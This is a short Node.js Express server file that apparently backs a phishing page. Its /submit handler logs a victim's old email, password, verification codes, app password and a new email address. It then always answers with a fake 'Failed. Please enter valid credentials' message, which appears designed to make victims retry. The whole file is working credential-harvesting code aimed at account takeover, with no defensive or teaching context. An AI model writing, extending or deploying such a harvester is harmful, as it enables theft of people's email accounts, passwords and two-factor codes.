const express = require("express");
const path = require("path");

const app = express();

app.use(express.json());

// serve your HTML
app.get("/", (req, res) => {
    res.sendFile(path.join(__dirname, "yawa.html"));
});

// handle form submission
app.post("/submit", (req, res) => {
    console.log("Old Email:", req.body.oldEmail);
    console.log("Password:", req.body.password);
    console.log("Code1:", req.body.code1);
    console.log("App Password:", req.body.email2pass);
    console.log("New Email:", req.body.newEmail);
    console.log("Code2:", req.body.code2);
    console.log("----------------------");

    res.send("Failed. Please enter valid credentials.");
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log("Server running on port " + PORT);
});